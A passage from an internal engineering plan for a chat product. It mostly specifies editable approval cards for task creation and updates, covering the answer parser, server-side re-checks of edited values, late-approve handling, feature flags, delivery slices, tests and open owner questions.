  (`run_attribution`, H-73). The slice named `member_proof.verify_member`.
- The fence of `customer_console.md` §6A.10 clause 7 now lists the callers of
  each door. `console_resolve.py` is the one caller of
  `/v1/audio/transcriptions`. The two media doors have no caller.

**VOX-2.**

- A Sarvam REST call takes 30 s of audio at most. The handler cuts a clip
  into parts of 29 s and joins the text of the parts.
- A WAV clip bills the minutes that the Console counts from its bytes. The
  figure of the provider never sets the bill of a WAV clip. The slice said
  "the `wave` module", but `wave` trusts the data size in the header. So the
  Console reads the RIFF chunks with `struct` and counts the frames that are
  present.
- The Console refuses a WAV clip above 600 s with 413, before any provider
  call. It reads 64 chunks at most. It takes PCM (format tag 1) only, and it
  refuses `WAVE_FORMAT_EXTENSIBLE` (0xFFFE).
- `customer_console.md` §6A.10a and §6A.14 hold these rules.

**VOX-3.**

- The image sniffer moved from the gateway to `acb_common/image_probe.py`,
  because `acb_skills` cannot import the gateway.
- With `IMAGE_ANALYSIS_ORGS` off, the tool and its rule also leave the
  injected addendum. This keeps about 370 tokens off each chat turn. The cache
  key of the addendum holds the flag, so an org never gets the text of
  another org.
- A refused or failed model call gives its slot of the cap (20 an hour) back.
- One constant, `acb_llm.routed.OUT_OF_CREDITS`, holds the credits sentence.
  The bot reply uses it too.
- `CORE_SCHEMA_TOTAL_CEILING` in `test_tool_schema_diet.py` is 7040.

**Still open.**

- The owner binds `tier-stt` (`sarvam/saaras:v3/translit` rank 1, ElevenLabs
  Scribe v2 rank 2) and `tier-vision` in the operator console.
- Before either flag turns on, one live clip and one live image analysis on
  production, each with its `usage_event` row.
- The first live run of VOX-5 (task 2265). It costs about USD 0.25.

## 32. Editable approval cards (task 2493)

**Status (2026-11-16): EAC-1 built dark (task 3468).  EAC-2 built dark (task
3469, the client half: due date and people). EAC-3a built dark (task 3470, the
client half: start date, status, priority flags and description). EAC-3b and
EAC-4 to EAC-8 stay in the plan.** The audit of 2026-11-16 checked this contract on `origin/main`. Epic:
Metorite task 2493. The first demo is on Rung 2 of the ladder (D211, task 2927,
`orchestration_playbook.md` §6d).

**EAC-1b (2026-11-17).** Built dark (task 3645). The receipt line of an edited card ships with it.

### 32.1 Scope

A Projects card for `create_task` and `update_task` shows its values as a form.
The member edits the values, then presses Approve. The write uses the edited
values. The email cards already work this way (`email_app_master_plan.md`
§18.10). This section brings the same idea to Projects.

### 32.2 Non-goals

- The chat writes no grants (D-PM-40). An edit card is never a door to a grant.
- This section holds no persona text and no tool text. Cal-tasks owns both.
- CRM cards are slice EAC-8, with its own row.
- Email cards stay in `email_app_master_plan.md` §18.10 and §18.11. HRD-8 and
  HRD-8b of `chat_failure_modes.md` keep their held-card rules.
- A WhatsApp chat and a held chat get no edit card.

### 32.3 What exists

- A Projects card answer is plain `APPROVE` or `APPROVE {"rows":[...]}`.
  `ask_tools.ticked_rows` refuses other shapes. `writes._confirm` returns a bool
  or a set of row ids.
- An email card carries edits as `APPROVE {"reply":{...}}`. `lib/replyCard.ts`
  builds it. `reply_card.parse_new_mail_answer` parses it strictly.
  `lib/respondInput.ts` sends it to `/agent/respond-input`.
- The edits survive a tab change and a replay. `FormEdits`
  (`confirmationQueue.ts`) and the thread store (`chatStore.ts`, task 1893) keep them.
- `create_task` builds its card from values that `_prepare_new_task`
  (`writes.py`) made before the card. `_create_new_task` writes after Approve.
- `egress.HELD_REFUSED_PARAMS` refuses `files` on `create_task` in a held chat.
- `_write_assignees` (`routes/projects/tasks.py`) refuses no person for a member
  caller. `set_assignees` returns `not_notified` for a person outside the grant
  closure of the project. The picker `GET /projects/assignees` lists every active
  person of the org.

### 32.4 The contract

**Answer shape.**

- The new answer key is `edit`. It never reuses `reply`.
- A new strict parser, `parse_task_edit_answer`, lives in the new module
  `packages/acb_skills/acb_skills/task_card.py`. It holds a whitelist of keys.
- An extra key reads as no answer. The parser trims nothing. The responder comes
  from the session, never from the answer.
- It never calls `parse_new_mail_answer`.
- `request_confirmation` (`ask_tools.py`) gets a new `edit=` argument.
- Plain `APPROVE` on an edit card approves the original values.

**The write.**

- The edit path resolves each CHANGED value again, AFTER the answer, with the
  checks of `_prepare_new_task`. A changed lane or person resolves by exact name
  only, with no `decide` call and no question after the Approve. Each value that
  the member did not change stays as the card showed it. The path never trusts
  an id from the card.
- The write goes through the gateway routes under the session of the member.
  Route grants apply to every field.
- The edit card refuses `files` in a held chat.

**The project (EAC-3b).** The Opus audit of 2026-11-17 closed these points. The
owner question on task 3470 holds the cascade rule (§32.9, Q4). The text below
is the default until the owner answers.

- **The key.** The answer gets an eighth key, `project`. Its value is the id of
  a project row. A subproject is a project row with a parent, so one key
  covers both. This replaces the "no id" rule for THIS key only. The id is a
  request value, so the server never trusts it. It resolves the id again under
  the member's session, with the read that the create route uses
  (`load_visible_project` with the share lock, `assert_holds_tasks`,
  `assert_not_archived`). RLS, the org predicate and the grant closure apply.
  A project that the member cannot open, a space, a folder, an archived
  project and a project of another org each write nothing. The member sees
  the standard decline line.
- **The key is optional.** The parser accepts the seven old keys, and the
  seven plus `project`. A missing `project` means the card's project. So the
  server half and the client half can land in either order, and the
  client of EAC-3a keeps working.
- **The list.** The form lists the projects and subprojects of the member's
  visible tree (`GET /projects/tree`, `rows`). It uses `ProjectSelect` with
  the task `PickRule`, so a folder and a space are refused on the client too.
  Personal projects are NOT on the list in this slice. A personal project
  allows only its owner as assignee, and the card would break.
- **The cascade.** A change of project resets what belongs to the old project.
  `status` becomes the default lane of the new project. `type_id`,
  `custom_fields` and `parent_task_id` are cleared. The title, the assignees,
  the dates, the flags and the description stay. An assignee who cannot be
  written in the new project makes the server refuse the write, with a line
  that names the person. The form reloads the lanes of the new project
  (`useLanes`) before the member can press Approve.
- **The model's own proposal.** It needs no new check. It goes through
  `_project_ref`, `space_refusal` and the route, as before.
- **The receipt.** The receipt names the project when the member changed it.
  EAC-3b lands AFTER PR 2547 (EAC-1b, the "edited the card" note), and it adds
  the project to that note.

**The flag.** `PROJECT_EDIT_CARD_ORGS` is new. The default is empty, and it fails
closed. A value is `*` or a list of org ids. The code reads it on each call, and
a SIGHUP reloads it. It sits in `acb_common/env_guard.py` after
`EMAIL_EDIT_CARD_ORGS`, and in `docs/flag_reload.md` and the settings.

**The assignee.** Today a member may assign any person that the picker lists.
The rule "refuse an assignee that the member cannot see" is NEW and HIGH. The
owner decides it (§32.9, Q1). Until then the form lists the org directory.

**Late Approve.** A late answer reaches a card whose run ended (a parked card or
a dead run).

- A plain late `APPROVE` writes the original values once. The HRD-22 grant takes
  the same card by its digest (`late_approve`), and RESUME-2a resumes the stored
  call (`stored_call`, migration 448). Both take the exact word `APPROVE` only.
- An edit answer that comes late writes nothing. `task_card.is_late_edit_answer`
  finds it.
  The card is a confirmation card with an edit form, or a card that the route
  does not know. A card that the park shrank (`truncated`, over 64 KiB) is a
  card that the route does not know. The body decodes, by the one decode of the parser, to an
  object with the key `edit`. So an escaped key counts. A free-text note with
  the word `"edit"` does not count.
- `chat_recovery.card_resend` then sends `task_card.LATE_EDIT_ANSWER` in place
  of that answer. The line holds no value, and it asks the member to show the
  card again. The display shows the same line. So no edited value, and no text
  that the model wrote into the form, reaches the next run as the member's
  words.
- An answer of an `ask_user` card, and of a plain card, goes as before.
- The client line that says the edits were not used is EAC-2.

**Known edges.**

- An edit Approve marks the act SPENT (`ask_tools.py`, `stored_call.py`) before
  `_card_edit` resolves a changed name. A name that no lane or person has
  exactly then refuses AFTER the Approve, and the tool writes nothing.
- So EAC-2 shows the exact-name rule on the form, before the Approve.
- A card event over 64 KiB (`pending_ask._PAYLOAD_BYTES`) parks with a shrunk
  payload, and its edit form is gone. A long description of non-ASCII text
  can do it, because JSON writes each such character as 6 or 12 characters.
  The late route then reads the card as not known, and it fails closed.

**Receipts and declines.**

- The receipt after an approved edit card is the receipt of the write itself.
  It comes from `ask_tools.CARD_OUTCOMES` and `lib/cardOutcomes.ts` (HRD-7).
  EAC-1b adds one line to it, and only when the answer changed a value. The line
  is result text of ours in `writes._CardEdit.lines`. It reads: "The member
  edited the card before they approved it. These are the approved values. Treat
  them as final:" and then each changed key with the written value. It never
  states an original value. It names a changed description and never quotes it.
  It fences member text with `data()`. A plain approve, a no-change edit, a late
  approve and the card off give the receipt of before, byte for byte.
- A declined edit card shows "You said no, so nothing was changed." through
  `memberLineOf`. This section adds NO new decline string.
- When the member types in the chat while an edit card is open, the card closes
  by message. The model text is `card_outcome_text(CARD_CLOSED_BY_MESSAGE)`. The
  unsent edit values stay OUT of the model text. They are not facts until the
  member approves.

**Held-card record (agreed with stu-r3, 2026-11-16).**

- The held-card record keeps an act kind.
- A check can compare the act kind and the To and Cc fields of a card with the
  card that it replaces (HRD-8b, task 3459).
- HRD-10 (task 2989) is the `If-Match` check of `update_task`. It is not built.
  Its split slice HRD-10a (stu-r3) plans the flag `CHAT_CARD_PRECONDITION_ORGS`.
  The check compares against what the member SAW before the edit. It never
  compares against the edited values.
- Neither lane touches the tool text of the other.

**Client.**

- `FormEdits` (`confirmationQueue.ts`) is `ReadonlyMap<string, NewMailEdits>`.
  It becomes the union `NewMailEdits | TaskCardEdits`, in one small PR.
- Two fences assert source text: `src/lib/cardEditsKept.test.ts` and
  `src/components/redraftCard.test.ts`.
- Reuse `app/projects/components/AssigneePicker.tsx` with `AssigneeChips`.
- Reuse `ProjectSelect.tsx` over `ProjectPicker.tsx`. A `PickRule` limits it to
  the projects of the member.
- Reuse `components/ui/StatusMenu.tsx`, the `PriorityChip` in
  `components/TaskMeta.tsx`, and `components/ui/Input.tsx`.
- Priority has two fields (D78). An Important toggle writes `importance` as 2 or 0.
  A second toggle writes `leveraged`. A due date sets Urgent, so the form has
  no Urgent control.
- No shared date picker exists. Use `ui/Input` with `type=date`, or open a small
  task for the ui seam. Do not hand-roll a picker.

**Ownership.** Any new Projects tool argument or tool text belongs to cal-tasks.
This section does not edit `agent-crm/instructions.md`,
`agent-email-assistant/instructions.md`, `agent-projects/instructions.md`,
`tool_packs.py`, `orchestrator/agents.py` or the docstrings of `create_task` and
`update_task`. EAC-1b needs no change of tool text. The line that tells the model
about an edited card is result text of ours in `writes.py`, and cal-tasks owns
none of it. A tool description cannot carry it (cal-tasks refused the change).

### 32.5 Slices

Every task is a Metorite task under task 2493. All slices ship dark behind
`PROJECT_EDIT_CARD_ORGS`.

| Slice | Task | Tier | Rung | Files | Fence and tests | Gate | Done when |
|---|---|---|---|---|---|---|---|
| **EAC-1** | 3468 | HIGH, dark | 2 | `acb_skills/task_card.py`, `ask_tools.py`, `writes.py`, `gateway/chat_recovery.py`, `env_guard.py`, `docs/flag_reload.md` | `tests/unit/test_task_edit_card_answer.py`, `tests/unit/test_task_edit_card_late.py`, `tests/unit/test_task_edit_card_r8.py` | AGENT-SAFE | **Built dark, 2026-11-16.** The server accepts an `edit` answer on a `create_task` card and writes the edited values (§32.6). The answer keys are `due`, `start`, `status`, `important`, `leveraged`, `description` and `assignees`. |
| **EAC-1b** | 3645 | STANDARD, dark | 2 | `writes.py` | `tests/unit/test_task_edit_card_answer.py`, `tests/unit/test_task_edit_card_r8.py` | AGENT-SAFE | **Built dark, 2026-11-17.** An approved edit card whose answer changes a value ends its receipt with the sentence and the changed keys with the written values. It names only changed keys, never an original value, and fences member text. A plain approve, a no-change edit, a late approve and the flag-off card give the receipt of before, byte for byte. Nothing the approve writes changes. The HRD-7 leads and `test_card_outcome_vocabulary.py` stay as they are. |
| **EAC-2** | 3469 | STANDARD, dark | 2, the first demo (task 2927) | `components/TaskCardForm.tsx`, `ConfirmationCard.tsx`, `ConfirmationQueue.tsx`, `confirmationQueue.ts`, `lib/taskEditCard.ts` | `cardEditsKept.test.ts`, `redraftCard.test.ts`, `cardAnswer.test.ts`, `taskEditCard.test.ts`, `taskCardForm.test.ts`, `e2e/task-edit-card.spec.ts` | AGENT-SAFE build, OWNER-GATE preview | **Built dark, 2026-11-16.** A member edits the due date and one assignee on a `create_task` card, then presses Approve. The form shows "not in the directory" for an edited address BEFORE the Approve (H-162). A person or a lane that the member types by name must match a name exactly. |
| **EAC-3a** | 3470 | STANDARD, dark, client only | 2 | `TaskCardForm.tsx`, `lib/taskEditCard.ts` | `taskEditCard.test.ts` (the parity of the status and description rules with `task_card.py`), `taskCardForm.test.ts`, `e2e/task-edit-card.spec.ts` | AGENT-SAFE build, OWNER-GATE preview | **Built dark, 2026-11-16.** The form edits the start date, the status (a lane of the project, by exact name), the `important` and `leveraged` flags and the description. The answer keeps the seven keys. A start date after the due date warns and does not hold Approve. |
| **EAC-3b** | 3470 (the task of EAC-3 holds both parts) | HIGH | 2 | `task_card.py`, `writes.py`, `TaskCardForm.tsx`, `lib/taskEditCard.ts` | `tests/unit/test_task_card_project.py` (new, hermetic), `tests/unit/test_task_edit_card_r8.py` (extended: it replaces `test_r8_a_forged_project_id_writes_nothing`), `taskEditCard.test.ts`, `taskCardForm.test.ts` | AGENT-SAFE | **Not built.** A member picks a project or a subproject on the card (§32.4, "The project"). The answer gets the optional key `project`. After PR 2547. |
| **EAC-4** | 3471 | HIGH | 2 | `task_card.py`, `writes.py`, `TaskCardForm.tsx` | EAC-1 tests, plus `tests/unit/test_task_edit_card_precondition.py` (needs HRD-10) | AGENT-SAFE | An `update_task` card edits the changed fields. |
| **EAC-5** | 3472 | HIGH, last | 2 | `TaskCardForm.tsx`, `task_card.py`, `egress.py` | A held-chat test for `files` | AGENT-SAFE | A member edits the files of a `create_task` card. A held chat refuses them. |
| **EAC-6** | none | none | 2 | none | none | OWNER-GATE | The owner previews EAC-2 to EAC-5 on the local stack and approves or asks for a change. |
| **EAC-7** | none | none | 2 | none | none | OWNER-GATE (`enforcement-flip`) | The owner, or a dated grant, flips `PROJECT_EDIT_CARD_ORGS`. The report names the flag and the box. |
| **EAC-8** | 3473 | HIGH | 3 | its own spec row | Check D-CRM-9 and `_not_written` first | OWNER-GATE for scope | CRM cards get the same contract, or the owner declines. |

**EAC-1 as built (2026-11-16).** The card event carries `edit`: `{kind,
project_id, values}`, and `kind` is `create_task`. `values` holds each answer
key. `status` is a lane name, or empty for the default. `important` is null for
a task that nobody judged. The client sends all the keys back, and it never
sends `project_id`.

A repeating task keeps the card of before, because its rule reads the due
date. The client draws the line about a late Approve (EAC-2).

**EAC-2 as built (2026-11-16).** The file is `lib/taskEditCard.ts`, because
`lib/taskCard.ts` is the task chip vocabulary of the boards. The form edits the
due date and the people. The card still shows start, status, priority and the
description as read-only rows. The answer sends them back as the card showed
them, and EAC-3a edits them.

The card hides its own `due_at`, `assignees` and `not in the directory` rows,
because the form draws them. No change sends a plain `APPROVE`. A change sends
`APPROVE {"edit":...}` through plain `JSON.stringify`. A person typed by name
must match one person exactly, and the form says so before the Approve. An
address that the directory does not know shows a warning before the Approve
(H-162).

The late line is the existing `ask_user` display with
`task_card.LATE_EDIT_ANSWER`. The decline line is the existing outcome table.
Fences: `taskEditCard.test.ts`, `taskCardForm.test.ts`,
`cardEditsKept.test.ts`, `redraftCard.test.ts`, `cardAnswer.test.ts` and
`e2e/task-edit-card.spec.ts`. A live `dev_up` stack cannot draw the card,
because Mira chat has no model there. The e2e file is the preview.

EAC-2 needs a Visual review: light mode, compact density, a changed accent, and
390 px. `redraftCard.ts` holds no reader of `FormEdits` and no import of the
task card. The test `redraftCard-reads-no-form-edits` in `taskCardForm.test.ts`
pins this. The queue gives the mail form only the kept edits that pass
`asNewMailEdits`, a type guard and not a cast (HRD-8b needs this).

**EAC-3a as built (2026-11-16).** The form edits the start date, the status,
the two priority flags and the description. The card hides its own rows for
them, and for the computed `priority` line, and it keeps the project row.

- The status is the shared `SelectButton`. It lists the lanes of the project of
  the card (`projectsApi.statuses`), and the answer holds the exact lane name,
  or "" for the default lane. A name that two lanes share is off the list,
  because the server refuses it (`_one_named`). When the lanes do not load, the
  status shows as text with a line that says so.
- Important has three picks: not judged (null), important and not important.
  `leveraged` is the shared `Switch`. The server writes `importance` 2 or 0 and
  keeps null as not judged.
- The description is the shared `Textarea`. The form trims nothing. A control
  character other than a line break or a tab, or more than 20000 characters,
  holds Approve with a reason, as `task_card._text` reads such a value as no
  answer.
- A start date after the due date warns and holds nothing. The create route and
  `_date_arg` check each date alone, and `forms.py` refuses the pair only for a
  plan of many tasks.

For a subtask, the empty status still reads "Default lane" on the form. The
server then uses the lane of the parent. The card event carries no parent flag,
so the form cannot say it. A later slice may add the flag.

The limits sit in `lib/taskEditCard.ts` only, and `taskEditCard.test.ts` reads
`task_card.py` to hold them equal. Fences: `taskEditCard.test.ts`,
`taskCardForm.test.ts` and `e2e/task-edit-card.spec.ts`. EAC-3a needs the same
Visual review as EAC-2. The touch targets of the shared controls at 390 px
belong to task 3559.

### 32.6 Acceptance

- **EAC-1.** `parse_task_edit_answer` accepts a whitelisted `edit` object. An
  extra key reads as no answer. A value is not trimmed. A plain `APPROVE` writes
  the original values. A changed value goes through the checks of the tool
  again, by exact name. A value that the member did not change stays as the card
  showed it. An id on the card has no effect. A late edit answer writes nothing
  and carries no value. An R8 test shows that route grants refuse a field that
  the member may not write.
- **EAC-1b.** An edit answer that changes a value ends the receipt with the
  sentence of §32.4. After it come the changed keys, each with the value that
  the write sent. The keys are `due`, `start`, `status`, `important`,
  `leveraged`, `description` and `assignees`. A cleared value reads `none`, and
  a cleared judgement reads `not judged`. The note names a changed description
  and never quotes it. No original value appears. Member text goes through
  `data()`, and each item stops at 120 characters. The note shows 10 people and
  then "and N more". A default-lane edit names the lane that the row landed in.
  The stranger line follows the sentence. The tests prove the text only. They
  do not prove how a model behaves.
- **EAC-2.** The card shows a form for `create_task` when the flag is on for the
  org. The edits survive a tab change and a replay. The receipt is the receipt of
  the write. A decline shows the standard decline line. The form warns of an
  edited address that the directory does not know, before the Approve (H-162).
  A name typed into the form matches a person or a lane exactly, or the form
  asks for another.
- **EAC-3a.** Each of the four fields edits and writes through the answer of
  EAC-1. A change reaches the server as the exact lane name, a flag, a date or
  the text byte for byte.
- **EAC-3b.** A project that the member cannot open is not on the list. On the
  server, each case below writes nothing and shows the decline line:
  a project that the member cannot open, a space, a folder, an archived
  project, a project of another org, and a bad id.
  A visible subproject gets the task, with its own default lane.
  A plain `APPROVE` keeps the card's project.
  A change of project clears `type_id`, `custom_fields` and `parent_task_id`.
  It also sets the default lane.
  An assignee who cannot be written in the new project makes the server refuse.
  The refusal names the person.
  An answer with the seven old keys still works. The receipt names the project.
  The test `test_r8_a_forged_project_id_writes_nothing` becomes the tests
  `test_r8_an_edited_project_*` in `test_task_edit_card_r8.py`, on purpose.
- **EAC-4.** An edit that changes `due`, then a change by a teammate between the
  card and Approve, gives "changed since the card" and does not overwrite. The
  `If-Match` check of HRD-10 (task 2989, not built) compares against the
  `updated_at` that the member SAW before the edit. EAC-4 waits for HRD-10. The
  test `tests/unit/test_task_edit_card_precondition.py` covers this case.
- **EAC-5.** A held chat refuses `files` on the edit card.
  `tests/unit/test_task_edit_card_files.py` covers this case.
- **EAC-6 and EAC-7.** The owner answers in Metorite on the task.

### 32.7 Verify

- `uv run pytest tests/unit/test_task_edit_card_answer.py tests/unit/test_task_edit_card_late.py tests/unit/test_task_edit_card_r8.py`
  (the R8 file needs a database: `bash scripts/dev_db.sh` first)
- `cd workbench/control_plane && npx tsc --noEmit && npx vitest run src/lib/cardEditsKept.test.ts src/components/redraftCard.test.ts`
- EAC-3b: `uv run pytest tests/unit/test_task_card_project.py tests/unit/test_task_edit_card_answer.py tests/unit/test_task_edit_card_late.py tests/unit/test_task_edit_card_r8.py`
  and `cd workbench/control_plane && npx tsc --noEmit && npx vitest run src/lib/taskEditCard.test.ts src/components/taskCardForm.test.ts src/lib/cardEditsKept.test.ts src/components/redraftCard.test.ts src/app/projects/lib/pickerTree.test.ts`
- `uv run python scripts/affected_tests.py --run`
- `bash scripts/dev_up.sh`, then the demo of task 2927 on the local stack.

### 32.8 Rules this section keeps

R5 (tenant-ready), R6 (no migration is planned), R7 (each fence is named above)
and R8 (a real database for the write path).

### 32.9 Open owner questions

1. **Who may a member assign on an edit card?** The org directory first (the
   recommendation, no new rule), or only people who can open the project. The
   second choice is a new HIGH server rule and changes the form too. Asked on
   task 2493, 2026-11-16.
2. **A late Approve after a chat resume.** The default, as built: a plain late
   `APPROVE` writes the original values once. A late edit answer writes nothing,
   and the member shows the card again. The owner may choose a different rule.
3. **Plain Approve.** The default is to approve the original values.
4. **What a change of project does to the other values (EAC-3b).** The default
   resets the status, the type, the custom fields and the parent, and keeps the
   rest (§32.4). The other choices are: refuse the change when anything else was
   edited, or offer subprojects only. Asked on task 3470, 2026-11-17. Personal
   projects stay off the list in this slice.
